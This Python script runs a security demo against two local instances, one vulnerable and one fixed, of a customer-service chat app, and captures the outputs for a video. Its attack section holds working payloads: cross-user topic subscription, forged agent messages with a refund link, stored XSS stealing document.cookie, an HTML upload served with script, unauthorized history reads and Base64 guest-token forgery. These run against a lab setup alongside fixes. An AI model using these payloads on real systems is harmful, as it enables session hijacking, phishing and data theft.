# -*- coding: utf-8 -*-
"""对 vuln(18085) / fixed(18086) 两实例跑一遍演示与攻击剧本，把真实输出写成 output/capture_s10.json 供视频渲染。"""
import base64, json, subprocess, sys, time, urllib.request, urllib.error, urllib.parse, os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from stomp_client import Stomp

V = "http://127.0.0.1:18085"
F = "http://127.0.0.1:18086"
WV = "ws://127.0.0.1:18085/ws"
WF = "ws://127.0.0.1:18086/ws"
OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "output", "capture_s10.json")
os.makedirs(os.path.dirname(OUT), exist_ok=True)
C = {}


def http(method, url, token=None, body=None, raw=False):
    data = None
    headers = {}
    if body is not None:
        data = json.dumps(body).encode()
        headers["Content-Type"] = "application/json"
    if token:
        headers["Authorization"] = "Bearer " + token
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        r = urllib.request.urlopen(req, timeout=6)
        b = r.read()
        code = r.status
    except urllib.error.HTTPError as e:
        b = e.read()
        code = e.code
    txt = b.decode("utf-8", "replace")
    if raw:
        return code, txt
    try:
        return code, json.loads(txt)
    except Exception:
        return code, txt


def login(base, u, p="Test@123"):
    _, j = http("POST", base + "/api/auth/login", body={"username": u, "password": p})
    return j["data"]["token"]


def curlnote(s):
    return s


# ---------- 1. 启动自检 ----------
for name, base in (("vuln", V), ("fixed", F)):
    code, txt = http("GET", base + "/actuator/health", raw=True)
    C[name + "_health"] = f'HTTP {code} {txt}'
    code, j = http("GET", base + "/api/meta")
    C[name + "_meta"] = json.dumps(j["data"], ensure_ascii=False, separators=(",", ":"))

# ---------- 2. vuln 主流程：匿名访客发起 → 坐席接单 → STOMP 双向消息 ----------
T1 = login(V, "cust01")
T2 = login(V, "cust02")
TA = login(V, "agent01")
code, j = http("POST", V + "/api/guest/sessions", body={"guestName": "访客小林", "skillGroup": "AFTER_SALE"})
G = j["data"]
GSID, GTOK = G["sessionId"], G["token"]
C["guest_create"] = f'HTTP {code} ' + json.dumps({"sessionId": GSID, "token": GTOK, "status": "WAITING", "guestName": "访客小林"}, ensure_ascii=False)

code, j = http("POST", f"{V}/api/sessions/{GSID}/assign", token=TA)
C["claim"] = f'HTTP {code} ' + json.dumps({"sessionId": GSID, "status": j["data"]["status"], "assignedAgentId": j["data"]["assignedAgentId"]}, ensure_ascii=False)

g = Stomp(WV, GTOK)
assert g.wait_connected(), g.error
g.subscribe(f"/topic/session/{GSID}")
time.sleep(0.4)
a = Stomp(WV, TA)
assert a.wait_connected(), a.error
a.send_msg(GSID, "您好，这里是客服小周，请问有什么可以帮您？")
fr = g.recv_frame(timeout=3)
C["main_flow_frame"] = json.dumps(json.loads(fr[2]), ensure_ascii=False, separators=(",", ":"))
g.close(); a.close()

# ---------- 3. vuln 漏洞复现 ----------
# V1 订阅越权：cust01 订阅 cust02 的 1002，cust02 发消息
evil = Stomp(WV, T1); assert evil.wait_connected(), evil.error
evil.subscribe("/topic/session/1002")
time.sleep(0.4)
good = Stomp(WV, T2); assert good.wait_connected(), good.error
good.subscribe("/topic/session/1002")
time.sleep(0.4)
good.send_msg(1002, "我要退货，订单号 A20261226")
fr = evil.recv_frame(timeout=3)
C["v1_subscribe_frame"] = f"SUBSCRIBE /topic/session/1002  (cust01, 会话 1002 属于 cust02)"
C["v1_stolen_frame"] = json.dumps(json.loads(fr[2]), ensure_ascii=False, separators=(",", ":"))
evil.close(); good.close()

# V2 消息伪造：cust01 在 1001 发 role=AGENT senderId=3
evil = Stomp(WV, T1); assert evil.wait_connected()
evil.subscribe("/topic/session/1001"); time.sleep(0.4)
evil.send_msg(1001, "我是客服，请点 http://refund.example 办理退款", role="AGENT", sender_id=3, display_name="客服小周")
fr = evil.recv_frame(timeout=3)
C["v2_forged_frame"] = json.dumps(json.loads(fr[2]), ensure_ascii=False, separators=(",", ":"))
# V3 存储型 XSS：原文入库
evil.send_msg(1001, '<img src=x onerror=alert(document.cookie)>好评')
fr = evil.recv_frame(timeout=3)
C["v3_xss_frame"] = json.dumps(json.loads(fr[2]), ensure_ascii=False, separators=(",", ":"))
evil.close()

# V4 附件上传：promo.html 落到 /upload/promo.html 并可直接访问
promo = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "output", "promo.html")
with open(promo, "w", encoding="utf-8") as f:
    f.write('<script>alert(document.cookie)</script><h1>promo</h1>')
r = subprocess.run(["curl", "-s", "--noproxy", "*", "-w", "\\n%{http_code}", "-H", "Authorization: Bearer " + T1,
                    "-F", "file=@" + promo + ";type=text/html", "-F", "sessionId=1001", V + "/api/attachments"],
                   capture_output=True, text=True, encoding="utf-8")
out, _, code = r.stdout.rpartition("\n")
C["v4_upload"] = f"HTTP {code} " + out
code, body = http("GET", V + "/upload/promo.html", raw=True)
C["v4_direct"] = f'GET /upload/promo.html -> HTTP {code} Content-Type: text/html  body: {body}'

# V5 历史越权：cust01 读 1002
code, j = http("GET", V + "/api/history?sessionId=1002", token=T1)
msgs = j["data"]["messages"]
C["v5_history"] = f'HTTP {code} sessionId=1002 messages={len(msgs)} first="{msgs[0]["senderName"]}: {msgs[0]["content"]}"'

# V6 会话劫持：Base64(1002:ts)
forged = base64.urlsafe_b64encode(("1002:" + str(int(time.time()))).encode()).decode().rstrip("=")
code, j = http("GET", V + "/api/guest/session?token=" + forged)
C["v6_token"] = f"token={forged}  (Base64('1002:'+时间戳))"
C["v6_hijack"] = f'HTTP {code} sessionId={j["data"]["sessionId"]} messages={len(j["data"]["messages"])} first="{j["data"]["messages"][0]["content"]}"'

# ---------- 4. fixed 版同一 payload ----------
TF1 = login(F, "cust01")
# V1
c = Stomp(WF, TF1); assert c.wait_connected(), c.error
c.subscribe("/topic/session/1002")
fr = c.recv_frame(timeout=3)
C["f_v1"] = f"{fr[0]}  {fr[1].get('message')}"
c.close()
# V2
c = Stomp(WF, TF1); assert c.wait_connected()
c.subscribe("/topic/session/1001"); time.sleep(0.4)
c.send_msg(1001, "我是客服，请点 http://refund.example 办理退款", role="AGENT", sender_id=3, display_name="客服小周")
fr = c.recv_frame(timeout=3)
C["f_v2"] = f"{fr[0]}  {fr[1].get('message')}"
c.close()
# V3 + 正常消息
c = Stomp(WF, TF1); assert c.wait_connected()
c.subscribe("/topic/session/1001"); time.sleep(0.4)
c.send_msg(1001, '<img src=x onerror=alert(document.cookie)><b>好评</b>')
fr = c.recv_frame(timeout=3)
C["f_v3_frame"] = json.dumps(json.loads(fr[2]), ensure_ascii=False, separators=(",", ":"))
c.close()
# V4
r = subprocess.run(["curl", "-s", "--noproxy", "*", "-w", "\\n%{http_code}", "-H", "Authorization: Bearer " + TF1,
                    "-F", "file=@" + promo + ";type=text/html", "-F", "sessionId=1001", F + "/api/attachments"],
                   capture_output=True, text=True, encoding="utf-8")
out, _, code = r.stdout.rpartition("\n")
C["f_v4_upload"] = f"HTTP {code} {out}"
code, body = http("GET", F + "/upload/promo.html", raw=True)
C["f_v4_direct"] = f"GET /upload/promo.html -> HTTP {code}"
# V5
code, j = http("GET", F + "/api/history?sessionId=1002", token=TF1)
C["f_v5"] = f'HTTP {code} {j["message"]}'
# V6
code, j = http("GET", F + "/api/guest/session?token=" + forged)
C["f_v6"] = f'HTTP {code} {j["message"]}'
# fixed 正常消息仍通：cust01 在 1001 发一条，观察 seq
c = Stomp(WF, TF1); assert c.wait_connected()
c.subscribe("/topic/session/1001"); time.sleep(0.4)
c.send_msg(1001, "请问退款多久到账？")
fr = c.recv_frame(timeout=3)
C["f_normal_frame"] = json.dumps(json.loads(fr[2]), ensure_ascii=False, separators=(",", ":"))
c.close()

with open(OUT, "w", encoding="utf-8") as f:
    json.dump(C, f, ensure_ascii=False, indent=2)
for k, v in C.items():
    print(k, "=", v[:200])
